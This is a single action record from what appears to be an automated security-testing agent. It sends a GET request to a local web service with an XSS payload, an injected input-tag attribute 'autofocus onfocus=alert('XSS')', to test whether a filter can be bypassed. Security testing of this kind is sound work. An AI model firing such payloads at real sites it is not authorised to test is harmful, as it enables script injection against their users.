# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 验证input标签属性注入是否绕过过滤器触发XSS","directly_call_identifier":"probe_input_tag_attr_injection","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","keyword":"XSS","method":"GET","query-params":"name=x autofocus onfocus=alert('XSS') type=text","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32787/page"},"next_movements":[{"id":"verify_img_breakout_execution","op":"doing"}]}
```

